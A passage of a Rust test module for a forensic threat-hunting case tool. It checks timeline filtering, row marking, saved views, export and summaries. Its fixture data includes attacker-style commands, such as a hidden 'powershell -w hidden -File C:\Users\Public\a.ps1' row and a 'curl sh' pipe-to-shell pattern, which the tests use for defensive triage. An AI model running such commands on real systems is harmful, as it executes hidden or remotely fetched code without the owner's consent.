        let (t, case) = (timeline(), Case::default());
        let (f, by_score) = narrowing(&asked(&["hunt=candidate", "hunt=significant"]), &case).unwrap();
        assert_eq!(shown(&t, &f, by_score), vec![1, 2, 3]);
        // by score: what the hunt said first, then the score
        assert_eq!(shown(&t, &f, true), vec![1, 2, 3]);
        let (f, _) = narrowing(&asked(&["contains=command:programdata"]), &case).unwrap();
        assert_eq!(shown(&t, &f, false), vec![2]);
        let (f, _) = narrowing(&Asked { search: Some("curl sh".into()), ..Default::default() }, &case).unwrap();
        assert_eq!(shown(&t, &f, false), vec![3]);
        // a view every case has, by its name in any case, and a filter on top of it
        let (f, by_score) = narrowing(&Asked { view: Some("what the hunt flagged".into()), filters: vec!["host=SRV02".into()], ..Default::default() }, &case).unwrap();
        assert!(by_score);
        assert_eq!(shown(&t, &f, false), vec![2, 3]);
    }

    #[test]
    fn what_does_not_narrow_is_refused_with_its_code() {
        let case = Case::default();
        let e = narrowing(&asked(&["colour=red"]), &case).unwrap_err();
        assert_eq!((e.code(), e.error_number()), ("ERR_CASE_FILTER_INVALID", 8008));
        assert!(e.to_string().contains("--filter colour=red") && !e.to_string().contains("--ui-filter colour"), "{e}");
        let e = narrowing(&Asked { view: Some("nothing".into()), ..Default::default() }, &case).unwrap_err();
        assert_eq!((e.code(), e.error_number()), ("ERR_CASE_VIEW_NOT_FOUND", 8010));
        assert!(e.to_string().contains("\"Significant only\""), "{e}");
    }

    #[test]
    fn a_filter_is_written_as_the_parts_that_make_it() {
        let parts = ["host=WS01", "technique=scheduled task", "found=deleted", "user=System", "system=windows", "hunt=candidate", "hunt=significant", "score=30-70", "hour=sat,03", "contains=command:temp", "not-contains=user:system", "from=2026-10-26 00:00:00", "to=2026-10-27 23:59:59", "not-host=SRV02", "not-technique=cron", "marked", "gone"];
        let mut f = Filter::default();
        for p in parts {
            f.set(p).unwrap();
        }
        let written = filter_parts(&f);
        assert_eq!(written, parts.iter().map(|p| p.to_string()).collect::<Vec<_>>());
        let mut again = Filter::default();
        for p in &written {
            again.set(p).unwrap();
        }
        assert_eq!(again, f);
        assert_eq!(asked_said(&Filter::default(), false), "every row, in the order of time");
        let mut f = Filter::flagged();
        f.text = "curl".into();
        assert_eq!(asked_said(&f, true), "--filter hunt=candidate --filter hunt=significant --search \"curl\" --by-score");
        // an open score is written as it is asked
        let mut f = Filter::default();
        f.set("score=40").unwrap();
        assert_eq!(filter_parts(&f), ["score=40"]);
    }

    #[test]
    fn the_table_gives_each_row_its_number_in_the_timeline() {
        let t = timeline();
        let text = rows_table(&t, &[1, 3]);
        let lines: Vec<&str> = text.lines().collect();
        assert!(lines[0].trim_start().starts_with("ROW  TIME (UTC)") && lines[0].ends_with("COMMAND"), "{text}");
        assert!(lines[1].trim_start().starts_with("2  2026-10-27 02:10:00  WS01") && lines[1].contains("significant") && lines[1].ends_with("powershell -w hidden -File C:\\Users\\Public\\a.ps1"), "{text}");
        assert!(lines[2].trim_start().starts_with("4  no date") && lines[2].contains("cron"), "{text}");
        assert_eq!(lines[3], "2 of 4 row(s)");
    }

    #[test]
    fn rows_are_named_by_number_by_span_or_as_the_ones_shown() {
        assert_eq!(rows_named("3", 4, None).unwrap(), [2]);
        assert_eq!(rows_named("4, 1-2,2", 4, None).unwrap(), [0, 1, 3]);
        assert_eq!(rows_named("shown", 4, Some(&[3, 1])).unwrap(), [3, 1]);
        for (bad, why) in [("0", "not a span"), ("5", "no row 5"), ("2-1", "not a span"), ("x", "not a row number"), ("", "no row is named"), ("shown", "needs something that narrows")] {
            let e = rows_named(bad, 4, None).unwrap_err();
            assert_eq!((e.code(), e.error_number()), ("ERR_CASE_MARK_INVALID", 8009));
            assert!(e.to_string().contains(why), "{bad}: {e}");
        }
        assert!(rows_named("shown", 4, Some(&[])).unwrap_err().to_string().contains("no row matches"));
    }

    #[test]
    fn a_mark_is_written_to_the_timeline_and_read_back() {
        let dir = scratch("mark");
        let (path, case) = case_in(&dir);
        let (tpath, mut t) = timeline_of(&path, &case).unwrap();
        let said = mark(&mut t, &tpath, &[1, 2], Some("Suspicious"), Some("seen with the task")).unwrap();
        assert!(said.starts_with("2 row(s): marked suspicious, note written."), "{said}");
        let (_, mut t) = timeline_of(&path, &case).unwrap();
        assert_eq!((t.rows[1].cols[col::VERDICT].as_str(), t.rows[1].cols[col::NOTES].as_str()), ("suspicious", "seen with the task"));
        assert_eq!(t.marked, 2);
        assert!(t.rows[0].cols[col::VERDICT].is_empty());
        // the verdict alone: the note stays; `none` takes the verdict off and the note stays
        mark(&mut t, &tpath, &[1], Some("confirmed"), None).unwrap();
        assert_eq!((t.rows[1].cols[col::VERDICT].as_str(), t.rows[1].cols[col::NOTES].as_str()), ("confirmed", "seen with the task"));
        let said = mark(&mut t, &tpath, &[1, 2], Some("none"), Some("")).unwrap();
        assert!(said.contains("verdict taken off, note taken off"), "{said}");
        assert_eq!(timeline_of(&path, &case).unwrap().1.marked, 0);
        // what is not a mark changes nothing
        for (v, n) in [(Some("bad"), None), (None, None)] {
            assert_eq!(mark(&mut t, &tpath, &[0], v, n).unwrap_err().code(), "ERR_CASE_MARK_INVALID");
        }
        assert_eq!(mark(&mut t, &tpath, &[9], Some("benign"), None).unwrap_err().code(), "ERR_CASE_MARK_INVALID");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn notes_and_views_are_kept_in_the_case_where_the_window_keeps_them() {
        let dir = scratch("views");
        let (path, case) = case_in(&dir);
        assert!(notes(&case).starts_with("The case has no notes"));
        set_notes(Kept::Case(&path), "first seen on the 27th\n").unwrap();
        let (_, case) = case_of(&path).unwrap();
        assert_eq!(notes(&case), "first seen on the 27th\n");
        assert_eq!(crate::case::get_key(&path, KEY_NOTES), Some(serde_json::json!("first seen on the 27th")));

        let (f, by_score) = narrowing(&Asked { filters: vec!["host=SRV02".into()], search: Some("curl".into()), by_score: true, ..Default::default() }, &case).unwrap();
        let said = save_view(Kept::Case(&path), &case, " night shift ", f.clone(), by_score).unwrap();
        assert_eq!(said, "View \"night shift\" kept in the case: --filter host=SRV02 --search \"curl\" --by-score\n");
        let (_, case) = case_of(&path).unwrap();
        assert_eq!(saved_views(&case), vec![SavedView { name: "night shift".into(), filter: f, by_score: true, ..Default::default() }]);
        // it is asked for by name, and is listed
        let (again, order) = narrowing(&Asked { view: Some("Night Shift".into()), ..Default::default() }, &case).unwrap();
        assert_eq!((shown(&timeline(), &again, order), order), (vec![3], true));
        let listed = views_text(&case);
        assert!(listed.contains("\"What the hunt flagged\"") && listed.contains("\"night shift\"") && listed.contains("--filter host=SRV02"), "{listed}");
        // kept again under the same name it is replaced, not doubled
        assert!(save_view(Kept::Case(&path), &case, "night shift", Filter::flagged(), false).unwrap().contains("replaced"));
        let (_, case) = case_of(&path).unwrap();
        assert_eq!(saved_views(&case).len(), 1);
        assert_eq!(delete_view(Kept::Case(&path), &case, "nothing").unwrap_err().code(), "ERR_CASE_VIEW_NOT_FOUND");
        assert_eq!(delete_view(Kept::Case(&path), &case, "NIGHT SHIFT").unwrap(), "View \"night shift\" forgotten.\n");
        let (_, case) = case_of(&path).unwrap();
        assert!(saved_views(&case).is_empty());
        // the notes taken off
        set_notes(Kept::Case(&path), "").unwrap();
        assert_eq!(crate::case::get_key(&path, KEY_NOTES), None);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_rows_shown_are_written_as_a_timeline() {
        let dir = scratch("export");
        let t = timeline();
        let out = dir.join("out.csv");
        assert!(export(&t, &[1, 2], &out).unwrap().starts_with("2 of 4 row(s) written to "));
        let back = Timeline::load(&out).unwrap();
        assert_eq!(back.rows.len(), 2);
        assert_eq!(back.rows[0].cols, t.rows[1].cols);
        assert_eq!(export(&t, &[0], &dir.join("no").join("such").join("out.csv")).unwrap_err().code(), "ERR_CASE_WRITE_FAILED");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_summary_counts_what_the_overview_draws() {
        let t = timeline();
        let all: Vec<u32> = (0..4).collect();
        let text = summary("lab", &t, &all, None);
        assert!(text.starts_with("Case lab: 4 row(s), 2 host(s), 2026-10-26 to 2026-10-27 (UTC)\n"), "{text}");
        assert!(text.contains("Hunt: significant 1 · candidate 2 · habitual 1 · baseline 0 · not evaluated 0"), "{text}");
        assert!(text.contains("Marked by the analyst: 0 "), "{text}");
        let line = |starts: &str| text.lines().find(|l| l.starts_with(starts)).unwrap_or_else(|| panic!("no line {starts} in {text}")).split_whitespace().map(str::to_string).collect::<Vec<_>>();
        assert_eq!(line("SRV02")[1..], ["2", "2", "0"]);
        assert_eq!(line("WS01")[1..], ["2", "1", "1"]);
        assert_eq!(line("scheduled task")[2..], ["1", "1", "1"]);
        assert_eq!(line("21-30")[1..], ["1"]);
        assert_eq!(line("61-70")[1..], ["1"]);
        assert_eq!(line("2026-10-27")[1..], ["2", "2", "1"]);
        assert!(text.contains("1 row(s) have no date"), "{text}");
        // narrowed, it says by what and counts those rows only
        let text = summary("lab", &t, &[1], Some("--filter hunt=significant"));
        assert!(text.contains("Narrowed by --filter hunt=significant: 1 row(s)") && text.contains("Hunt: significant 1 · candidate 0"), "{text}");
    }

    #[test]
    fn a_case_without_a_timeline_says_so() {
        let dir = scratch("empty");
        let path = dir.join("new.faramir");
        std::fs::write(&path, r#"{"faramir_case": 1, "name": "new", "timeline": "new.csv", "evidence": []}"#).unwrap();
        let (path, case) = case_of(&path).unwrap();
        let e = timeline_of(&path, &case).unwrap_err();
        assert_eq!(e.code(), "ERR_CASE_UNREADABLE");
        assert!(e.to_string().contains("no timeline yet"), "{e}");
        assert_eq!(case_of(&dir.join("none")).unwrap_err().code(), "ERR_CASE_UNREADABLE");
        let _ = std::fs::remove_dir_all(&dir);
    }
}
